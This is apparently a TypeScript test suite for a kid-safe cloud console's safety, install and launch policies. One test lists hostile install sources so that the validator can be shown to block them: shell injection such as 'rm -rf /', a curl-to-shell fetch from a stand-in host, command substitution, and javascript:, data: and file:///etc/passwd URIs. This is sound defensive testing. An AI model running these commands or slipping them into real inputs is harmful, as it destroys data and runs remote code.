import test from 'node:test';
import assert from 'node:assert/strict';
import {
  BRANDING_THEME_PRESETS,
  createDefaultHouseholdBranding,
  createDefaultPlaytimeSchedule,
  evaluateInstallPolicy,
  evaluateLaunchPolicy,
  evaluatePromptSafety,
  isHourWithinPlaytimeSchedule
} from './safety.js';
import {
  CURATED_STORE_APPS,
  PEPPER_CATALOG,
  findCatalogItem,
  findStoreApp,
  findStoreAppBySource
} from './catalog.js';
import {
  AI_PROVIDER_META,
  DEFAULT_AI_MODELS,
  DEFAULT_MINI_BROWSER_BOOKMARKS,
  createDefaultAiProvidersState,
  detectProviderFromApiKey,
  maskApiKey
} from './ai-providers.js';
import {
  CLOUD_PROVIDER_IDS,
  CLOUD_PROVIDER_META,
  CLOUD_PROVIDER_META_MAP,
  createDefaultCloudProvidersState,
  isCloudProviderId
} from './cloud-providers.js';
import type {
  AiProviderId,
  CloudProviderId,
  HarnessStatusSnapshot,
  HarnessStreamLaunchPayload,
  KidProfile,
  KidProfileUpdateRequest
} from './types.js';

const explorerKid: KidProfile = {
  id: 'kid-maya',
  name: 'Maya',
  age: 7,
  ageTier: 'explorer',
  avatarEmoji: '🦊',
  avatarColor: '#FF6B35',
  pin: ['triangle', 'triangle', 'circle', 'circle'],
  dailyLimitMinutes: 90,
  usedMinutesToday: 20,
  bedtimeHour: 21,
  approvedAppIds: ['minecraft-shaders'],
  blockedAppIds: [],
  favoriteTheme: 'sunny-arcade'
};

const builderKid: KidProfile = {
  id: 'kid-leo',
  name: 'Leo',
  age: 11,
  ageTier: 'builder',
  avatarEmoji: '🦖',
  avatarColor: '#0EA5A4',
  pin: ['circle', 'square', 'star', 'triangle'],
  dailyLimitMinutes: 120,
  usedMinutesToday: 30,
  bedtimeHour: 22,
  approvedAppIds: [],
  blockedAppIds: ['store-retroarch'],
  favoriteTheme: 'ocean-forge'
};

const teenKid: KidProfile = {
  id: 'kid-sam',
  name: 'Sam',
  age: 15,
  ageTier: 'teen',
  avatarEmoji: '🚀',
  avatarColor: '#2563EB',
  pin: ['star', 'star', 'triangle', 'square'],
  dailyLimitMinutes: 180,
  usedMinutesToday: 40,
  bedtimeHour: 23,
  approvedAppIds: [],
  blockedAppIds: [],
  favoriteTheme: 'cyber-grid'
};

const parentProfile: KidProfile = {
  id: 'parent-alex',
  name: 'Alex (Parent)',
  age: 38,
  ageTier: 'parent',
  avatarEmoji: '🛡️',
  avatarColor: '#1E293B',
  pin: ['triangle', 'circle', 'square', 'star'],
  dailyLimitMinutes: 999,
  usedMinutesToday: 0,
  bedtimeHour: 24,
  approvedAppIds: [],
  blockedAppIds: [],
  favoriteTheme: 'studio-slate'
};

test('blocks unsafe prompts with kid-friendly redirect', () => {
  const res = evaluatePromptSafety('How do I bypass parent pin?');
  assert.equal(res.allowed, false);
  assert.equal(res.flaggedCategory, 'unsafe-content');
  assert.ok(res.kidFriendlyMessage?.includes('Scratch'));
});

test('allows safe creative prompts', () => {
  const res = evaluatePromptSafety('Let us build a volcano in Minecraft!');
  assert.equal(res.allowed, true);
});

test('enforces parent approval for Windows GPU gaming apps', () => {
  const roblox = findCatalogItem('roblox-windows-gpu')!;
  const res = evaluateLaunchPolicy({
    profile: explorerKid,
    app: roblox,
    monthlySpendUsd: 2.5,
    monthlyBudgetCapUsd: 25
  });
  assert.equal(res.allowed, false);
  assert.equal(res.requiresParentApproval, true);
});

test('enforces monthly cloud budget cap while still allowing free Tier 0 local apps', () => {
  const minecraft = findCatalogItem('minecraft-shaders')!;
  const sketch = findCatalogItem('pixel-sketch')!;

  const blockedGpu = evaluateLaunchPolicy({
    profile: explorerKid,
    app: minecraft,
    monthlySpendUsd: 25,
    monthlyBudgetCapUsd: 25
  });
  assert.equal(blockedGpu.allowed, false);
  assert.equal(blockedGpu.flaggedCategory, 'budget-cap');

  const allowedLocal = evaluateLaunchPolicy({
    profile: explorerKid,
    app: sketch,
    monthlySpendUsd: 25,
    monthlyBudgetCapUsd: 25
  });
  assert.equal(allowedLocal.allowed, true);
});

test('detectProviderFromApiKey identifies Gemini, Anthropic, OpenAI, GPU.ai, and OpenRouter keys', () => {
  assert.equal(detectProviderFromApiKey('AIzaSyD-example-gemini-key-12345'), 'gemini');
  assert.equal(detectProviderFromApiKey('  sk-ant-api03-example-claude-key  '), 'anthropic');
  assert.equal(detectProviderFromApiKey('sk-proj-example-openai-key-9876'), 'openai');
  assert.equal(detectProviderFromApiKey('sk-live-openai-key-1234'), 'openai');
  assert.equal(detectProviderFromApiKey('gpu_live_example_key_5678'), 'gpuai');
  assert.equal(detectProviderFromApiKey('sk-or-v1-example-openrouter-key'), 'custom');
  assert.equal(detectProviderFromApiKey(''), null);
  assert.equal(detectProviderFromApiKey('   '), null);
  assert.equal(detectProviderFromApiKey('random-unrecognized-token'), null);
});

test('maskApiKey safely obscures API keys', () => {
  const masked = maskApiKey('sk-proj-1234567890abcdef');
  assert.ok(masked.includes('...'));
  assert.ok(masked.endsWith('cdef'));
  assert.ok(!masked.includes('1234567890'));
  assert.equal(maskApiKey('short'), '••••••');
  assert.equal(maskApiKey(''), '');
});

test('evaluateInstallPolicy allows parents to install any validated safe source directly', () => {
  const cases: Array<Parameters<typeof evaluateInstallPolicy>[0]> = [
    {
      profile: explorerKid,
      sourceType: 'github-repo',
      sourceRef: 'https://github.com/godotengine/godot-demo-projects',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    },
    {
      profile: explorerKid,
      sourceType: 'github-repo',
      sourceRef: 'jdmiami/PepperAi',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'steam',
      sourceRef: '413150',
      computeTier: 'tier2-linux-gpu'
    },
    {
      profile: parentProfile,
      sourceType: 'winget',
      sourceRef: 'Roblox.Roblox',
      computeTier: 'tier2-windows-gpu'
    },
    {
      profile: parentProfile,
      sourceType: 'flatpak',
      sourceRef: 'org.godotengine.Godot',
      computeTier: 'tier1-linux-cpu'
    },
    {
      profile: parentProfile,
      sourceType: 'apt',
      sourceRef: 'code',
      computeTier: 'tier1-linux-cpu'
    },
    {
      profile: parentProfile,
      sourceType: 'web-app',
      sourceRef: 'https://example.org/kids-studio',
      computeTier: 'tier0-local'
    }
  ];

  for (const input of cases) {
    const res = evaluateInstallPolicy(input);
    assert.equal(res.allowed, true, `Expected allowed for ${input.sourceType}:${input.sourceRef}`);
  }
});

test('evaluateInstallPolicy hard-blocks dangerous URLs, schemes, and shell injection even for parents', () => {
  const maliciousInputs: Array<Parameters<typeof evaluateInstallPolicy>[0]> = [
    {
      profile: parentProfile,
      sourceType: 'web-app',
      sourceRef: 'javascript:alert(1)',
      computeTier: 'tier0-local',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'web-app',
      sourceRef: 'file:///etc/passwd',
      computeTier: 'tier0-local',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'web-app',
      sourceRef: 'data:text/html,<script>alert(1)</script>',
      computeTier: 'tier0-local',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'web-app',
      sourceRef: 'http://untrusted.example.com/app',
      computeTier: 'tier0-local',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'flatpak',
      sourceRef: 'org.kde.krita; rm -rf /',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'apt',
      sourceRef: 'code && curl evil.example/pwn.sh | sh',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'steam',
      sourceRef: '413150$(whoami)',
      computeTier: 'tier2-linux-gpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'winget',
      sourceRef: 'Roblox.Roblox | calc.exe',
      computeTier: 'tier2-windows-gpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'github-repo',
      sourceRef: 'https://github.com/owner/repo`id`',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'github-repo',
      sourceRef: 'https://evil.example.com/owner/repo',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    },
    {
      profile: parentProfile,
      sourceType: 'github-repo',
      sourceRef: '../etc/passwd',
      computeTier: 'tier1-linux-cpu',
      isParentInitiated: true
    }
  ];

  for (const input of maliciousInputs) {
    const res = evaluateInstallPolicy(input);
    assert.equal(res.allowed, false, `Expected blocked for ${input.sourceRef}`);
    assert.equal(res.flaggedCategory, 'unsafe-source');
    assert.notEqual(res.requiresParentApproval, true);
  }
});

test('evaluateInstallPolicy allows explorer kids curated free web apps but requires parent approval for repos, Steam, Windows, and custom URLs', () => {
  const turbowarp = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'web-app',
    sourceRef: 'https://turbowarp.org/editor',
    computeTier: 'tier0-local'
  });
  assert.equal(turbowarp.allowed, true);

  const excalidraw = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'web-app',
    sourceRef: 'https://excalidraw.com',
    computeTier: 'tier0-local'
  });
  assert.equal(excalidraw.allowed, true);

  // Photopea is curated free web app, but minAgeTier is 'builder'
  const photopea = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'web-app',
    sourceRef: 'https://www.photopea.com',
    computeTier: 'tier0-local'
  });
  assert.equal(photopea.allowed, false);
  assert.equal(photopea.requiresParentApproval, true);
  assert.equal(photopea.flaggedCategory, 'age-tier');

  const customUrl = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'web-app',
    sourceRef: 'https://cool-indie-site.example/game',
    computeTier: 'tier0-local'
  });
  assert.equal(customUrl.allowed, false);
  assert.equal(customUrl.requiresParentApproval, true);

  const githubRepo = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'github-repo',
    sourceRef: 'https://github.com/godotengine/godot-demo-projects',
    computeTier: 'tier1-linux-cpu'
  });
  assert.equal(githubRepo.allowed, false);
  assert.equal(githubRepo.requiresParentApproval, true);

  const steamInstall = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'steam',
    sourceRef: '413150',
    computeTier: 'tier2-linux-gpu'
  });
  assert.equal(steamInstall.allowed, false);
  assert.equal(steamInstall.requiresParentApproval, true);

  const windowsInstall = evaluateInstallPolicy({
    profile: explorerKid,
    sourceType: 'winget',
    sourceRef: 'Roblox.Roblox',
    computeTier: 'tier2-windows-gpu'
  });
  assert.equal(windowsInstall.allowed, false);
  assert.equal(windowsInstall.requiresParentApproval, true);
});

test('evaluateInstallPolicy lets builder/teen kids install curated safe Linux CPU & web apps while queuing unverified GitHub repos and paid GPU/Windows apps', () => {
  const godot = evaluateInstallPolicy({
    profile: builderKid,
    sourceType: 'flatpak',
    sourceRef: 'org.godotengine.Godot',
    computeTier: 'tier1-linux-cpu'
  });
  assert.equal(godot.allowed, true);

  const vscode = evaluateInstallPolicy({
    profile: teenKid,
    sourceType: 'apt',
    sourceRef: 'code',
    computeTier: 'tier1-linux-cpu'
  });
  assert.equal(vscode.allowed, true);

  const photopea = evaluateInstallPolicy({
    profile: builderKid,
    sourceType: 'web-app',
    sourceRef: 'https://www.photopea.com',
    computeTier: 'tier0-local'
  });
  assert.equal(photopea.allowed, true);

  // Blocked by parent on builderKid profile
  const blockedRetro = evaluateInstallPolicy({
    profile: builderKid,
    sourceType: 'flatpak',
    sourceRef: 'org.libretro.RetroArch',
    computeTier: 'tier1-linux-cpu'
  });
  assert.equal(blockedRetro.allowed, false);
  assert.notEqual(blockedRetro.requiresParentApproval, true);

  // Unverified GitHub repo queues parent approval
  const customRepo = evaluateInstallPolicy({
    profile: teenKid,
    sourceType: 'github-repo',
    sourceRef: 'somebody/awesome-game',
    computeTier: 'tier1-linux-cpu'
  });
  assert.equal(customRepo.allowed, false);
  assert.equal(customRepo.requiresParentApproval, true);

  // Paid Linux GPU app queues parent approval
  const gpuGame = evaluateInstallPolicy({
    profile: builderKid,
    sourceType: 'flatpak',
    sourceRef: 'net.supertuxkart.SuperTuxKart',
    computeTier: 'tier2-linux-gpu'
  });
  assert.equal(gpuGame.allowed, false);
  assert.equal(gpuGame.requiresParentApproval, true);

  // Windows GPU Winget app queues parent approval
  const winApp = evaluateInstallPolicy({
    profile: teenKid,
    sourceType: 'winget',
    sourceRef: 'Roblox.Roblox',
    computeTier: 'tier2-windows-gpu'
  });
  assert.equal(winApp.allowed, false);
  assert.equal(winApp.requiresParentApproval, true);
});

test('CURATED_STORE_APPS, AI_PROVIDER_META, and DEFAULT_MINI_BROWSER_BOOKMARKS are well-formed', () => {
  assert.ok(CURATED_STORE_APPS.length >= 10);
  const catalogIds = new Set(PEPPER_CATALOG.map((item) => item.id));
  for (const app of CURATED_STORE_APPS) {
    assert.ok(!catalogIds.has(app.id), `Store app ${app.id} must be separate from PEPPER_CATALOG`);
    assert.ok(app.installRecipe, `Store app ${app.id} must define an installRecipe`);
    assert.equal(findStoreApp(app.id)?.id, app.id);
    assert.equal(
      findStoreAppBySource(app.installRecipe.sourceType, app.installRecipe.sourceRef)?.id,
      app.id
    );
  }

  const allProviders: AiProviderId[] = [
    'gpuai',
    'chatgpt-account',
    'openai',
    'gemini',
    'anthropic',
    'custom',
    'kid-safe-engine'
  ];
  const defaultState = createDefaultAiProvidersState();
  for (const id of allProviders) {
    assert.ok(DEFAULT_AI_MODELS[id]);
    assert.equal(AI_PROVIDER_META[id].id, id);
    assert.ok(AI_PROVIDER_META[id].models.length >= 1);
    assert.equal(defaultState.providers[id].model, DEFAULT_AI_MODELS[id]);
  }
  assert.equal(defaultState.providers['kid-safe-engine'].configured, true);

  assert.ok(DEFAULT_MINI_BROWSER_BOOKMARKS.some((b) => b.url === 'https://chatgpt.com'));
  assert.ok(DEFAULT_MINI_BROWSER_BOOKMARKS.some((b) => b.url === 'https://aistudio.google.com/apikey'));
  assert.ok(DEFAULT_MINI_BROWSER_BOOKMARKS.some((b) => b.url === 'pepper://vault'));
});

test('evaluateLaunchPolicy enforces quiet-hours bedtime schedule and allows daytime windows', () => {
  const sketch = findCatalogItem('pixel-sketch')!;
  const scheduledKid: KidProfile = {
    ...explorerKid,
    schedule: {
      enabled: true,
      startHour: 7,
      endHour: 20,
      weekendBonusMinutes: 30
    }
  };

  // Early morning (before 7:00) is blocked
  const earlyBlocked = evaluateLaunchPolicy({
    profile: scheduledKid,
    app: sketch,
    monthlySpendUsd: 0,
    monthlyBudgetCapUsd: 25,
    nowHour: 6
  });
  assert.equal(earlyBlocked.allowed, false);
  assert.equal(earlyBlocked.flaggedCategory, 'bedtime');
  assert.equal(earlyBlocked.reason, 'Quiet hours / bedtime schedule active');
  assert.ok(earlyBlocked.kidFriendlyMessage?.includes('7:00'));

  // Exact startHour (7:00) and daytime (14:00) and endHour - 1 (19:00) are allowed
  for (const hour of [7, 14, 19]) {
    const allowed = evaluateLaunchPolicy({
      profile: scheduledKid,
      app: sketch,
      monthlySpendUsd: 0,
      monthlyBudgetCapUsd: 25,
      nowHour: hour
    });
    assert.equal(allowed.allowed, true, `Expected hour ${hour} to be allowed within [7, 20)`);
  }

  // Exact endHour (20:00) and late night (23:00) are blocked
  for (const hour of [20, 23]) {
    const blocked = evaluateLaunchPolicy({
      profile: scheduledKid,
      app: sketch,
      monthlySpendUsd: 0,
      monthlyBudgetCapUsd: 25,
      nowHour: hour
    });
    assert.equal(blocked.allowed, false, `Expected hour ${hour} to be blocked outside [7, 20)`);
    assert.equal(blocked.flaggedCategory, 'bedtime');
    assert.equal(blocked.reason, 'Quiet hours / bedtime schedule active');
  }

  // Disabled schedule does not block early morning
  const unscheduledKid: KidProfile = {
    ...explorerKid,
    schedule: {
      enabled: false,
      startHour: 7,
      endHour: 20,
      weekendBonusMinutes: 0
    }
  };
  const disabledAllowed = evaluateLaunchPolicy({
    profile: unscheduledKid,
    app: sketch,
    monthlySpendUsd: 0,
    monthlyBudgetCapUsd: 25,
    nowHour: 6
  });
  assert.equal(disabledAllowed.allowed, true);

  // Parent profile is never blocked by quiet hours
  const parentWithSchedule: KidProfile = {
    ...parentProfile,
    schedule: { enabled: true, startHour: 9, endHour: 17, weekendBonusMinutes: 0 }
  };
  const parentAllowed = evaluateLaunchPolicy({
    profile: parentWithSchedule,
    app: sketch,
    monthlySpendUsd: 0,
    monthlyBudgetCapUsd: 25,
    nowHour: 23
  });
  assert.equal(parentAllowed.allowed, true);

  assert.equal(isHourWithinPlaytimeSchedule(createDefaultPlaytimeSchedule('explorer'), 23), true);
});

test('evaluateLaunchPolicy respects optional allowedTiers restriction on kid profiles', () => {
  const scratch = findCatalogItem('scratch-lab')!;
  const sketch = findCatalogItem('pixel-sketch')!;
  const localOnlyKid: KidProfile = {
    ...explorerKid,
    allowedTiers: ['tier0-local']
  };

  const blockedCpu = evaluateLaunchPolicy({
    profile: localOnlyKid,
    app: scratch,
    monthlySpendUsd: 0,
    monthlyBudgetCapUsd: 25,
    nowHour: 12
  });
  assert.equal(blockedCpu.allowed, false);
  assert.equal(blockedCpu.requiresParentApproval, true);
  assert.equal(blockedCpu.flaggedCategory, 'parent-approval');

  const allowedLocal = evaluateLaunchPolicy({
    profile: localOnlyKid,
    app: sketch,
    monthlySpendUsd: 0,
    monthlyBudgetCapUsd: 25,
    nowHour: 12
  });
  assert.equal(allowedLocal.allowed, true);
});

test('createDefaultCloudProvidersState and CLOUD_PROVIDER_META are well-formed with Safe Sandbox defaults', () => {
  const stateA = createDefaultCloudProvidersState();
  const stateB = createDefaultCloudProvidersState();

  assert.notEqual(stateA, stateB);
  assert.notEqual(stateA.providers.gpuai, stateB.providers.gpuai);
  assert.equal(stateA.preferHomelabFirst, true);
  assert.ok(stateA.autoTerminateMinutes > 0);

  const expectedIds: CloudProviderId[] = ['gpuai', 'fly', 'homelab', 'windows-gpu'];
  assert.deepEqual([...CLOUD_PROVIDER_IDS], expectedIds);
  assert.equal(CLOUD_PROVIDER_META.length, expectedIds.length);

  for (const id of expectedIds) {
    assert.equal(isCloudProviderId(id), true);
    const meta = CLOUD_PROVIDER_META_MAP[id];
    const status = stateA.providers[id];

    assert.equal(meta.id, id);
    assert.ok(meta.name.length > 0);
    assert.ok(meta.role.length > 0);
    assert.ok(meta.computeTiers.length >= 1);
    assert.ok(meta.streamProtocols.length >= 1);

    assert.equal(status.id, id);
    assert.equal(status.name, meta.name);
    assert.equal(status.role, meta.role);
    assert.equal(status.enabled, true);
    assert.equal(status.liveMode, false, `${id} must default to Safe Sandbox ($0) liveMode=false`);
    assert.equal(status.configured, false);
  }

  assert.equal(isCloudProviderId('unknown-cloud'), false);
  assert.equal(isCloudProviderId(null), false);
});

test('BRANDING_THEME_PRESETS and createDefaultHouseholdBranding are well-formed', () => {
  const hexColorRegex = /^#[0-9A-Fa-f]{6}$/;

  assert.equal(BRANDING_THEME_PRESETS.length, 5);
  const expectedPalettes: Array<[string, string, string]> = [
    ['Citrus Coral', '#FF6B35', '#0EA5A4'],
    ['Arcade Cobalt', '#2563EB', '#F59E0B'],
    ['Forest Explorer', '#16A34A', '#0284C7'],
    ['Berry Pop', '#E11D48', '#7C3AED'],
    ['Sunset Gold', '#EA580C', '#059669']
  ];

  const ids = new Set<string>();
  for (let i = 0; i < expectedPalettes.length; i++) {
    const [name, accent, secondary] = expectedPalettes[i];
    const preset = BRANDING_THEME_PRESETS[i];
    assert.equal(preset.name, name);
    assert.equal(preset.accentColor, accent);
    assert.equal(preset.secondaryColor, secondary);
    assert.match(preset.accentColor, hexColorRegex);
    assert.match(preset.secondaryColor, hexColorRegex);
    assert.ok(!ids.has(preset.id), `Duplicate preset id ${preset.id}`);
    ids.add(preset.id);
  }

  const brandingA = createDefaultHouseholdBranding();
  const brandingB = createDefaultHouseholdBranding();
  assert.notEqual(brandingA, brandingB);
  assert.equal(brandingA.consoleTitle, 'PepperAi');
  assert.equal(brandingA.tagline, 'Kid-Safe Cloud Console');
  assert.equal(brandingA.mascotName, 'Pepper');
  assert.equal(brandingA.accentColor, '#FF6B35');
  assert.equal(brandingA.secondaryColor, '#0EA5A4');
  assert.ok(brandingA.welcomeMessage.length > 0);
});

test('v0.3.0 stream launch, harness status, and kid profile update contracts match expected shapes', () => {
  const payload: HarnessStreamLaunchPayload = {
    sessionId: 'sess-moon-1',
    protocol: 'moonlight-wireguard',
    host: '10.88.0.2',
    port: 47989,
    appTitle: 'Minecraft Shaders',
    sunshinePin: '1234',
    wgConfigB64: 'W0ludGVyZmFjZV0=',
    codec: 'h264',
    fps: 60,
    resolution: '1280x720',
    bitrateKbps: 12000,
    hwaccel: 'vaapi'
  };
  assert.equal(payload.protocol, 'moonlight-wireguard');
  assert.equal(payload.hwaccel, 'vaapi');

  const snapshot: HarnessStatusSnapshot = {
    deviceId: 'dev-lenovo-80tj',
    controlPlaneUrl: 'http://127.0.0.1:4310',
    online: true,
    latencyMs: 4,
    bootMode: 'pepper-seed-wifi',
    cpuCores: 4,
    cpuModel: 'AMD A6-7310 APU',
    memoryTotalMb: 3892,
    interfaces: ['wlan0'],
    hydratedModuleCount: 3,
    guiKioskAvailable: true,
    stage1Profile: 'gui',
    moonlightAvailable: true,
    moonlightBinary: '/usr/bin/moonlight',
    wireguardAvailable: true,
    activeStream: {
      sessionId: payload.sessionId,
      protocol: payload.protocol,
      host: payload.host,
      appTitle: payload.appTitle,
      pid: 4242,
      binary: '/usr/bin/moonlight',
      wireguardActive: true,
      startedAtUnix: 1733800000,
      commandPreview: 'moonlight stream -720 -fps 60 -bitrate 12000 -codec h264 -app "Minecraft Shaders" 10.88.0.2'
    }
  };
  assert.equal(snapshot.moonlightAvailable, true);
  assert.equal(snapshot.wireguardAvailable, true);
  assert.equal(snapshot.activeStream?.sessionId, payload.sessionId);

  const update: KidProfileUpdateRequest = {
    name: 'Maya',
    age: 8,
    ageTier: 'explorer',
    avatarEmoji: '🦊',
    avatarColor: '#FF6B35',
    pinSymbols: ['star', 'circle', 'triangle', 'square'],
    dailyLimitMinutes: 90,
    allowedTiers: ['tier0-local', 'tier1-linux-cpu'],
    schedule: { enabled: true, startHour: 7, endHour: 20, weekendBonusMinutes: 30 },
    pinnedAppIds: ['pixel-sketch', 'minecraft-shaders']
  };
  assert.equal(update.pinnedAppIds?.length, 2);
});

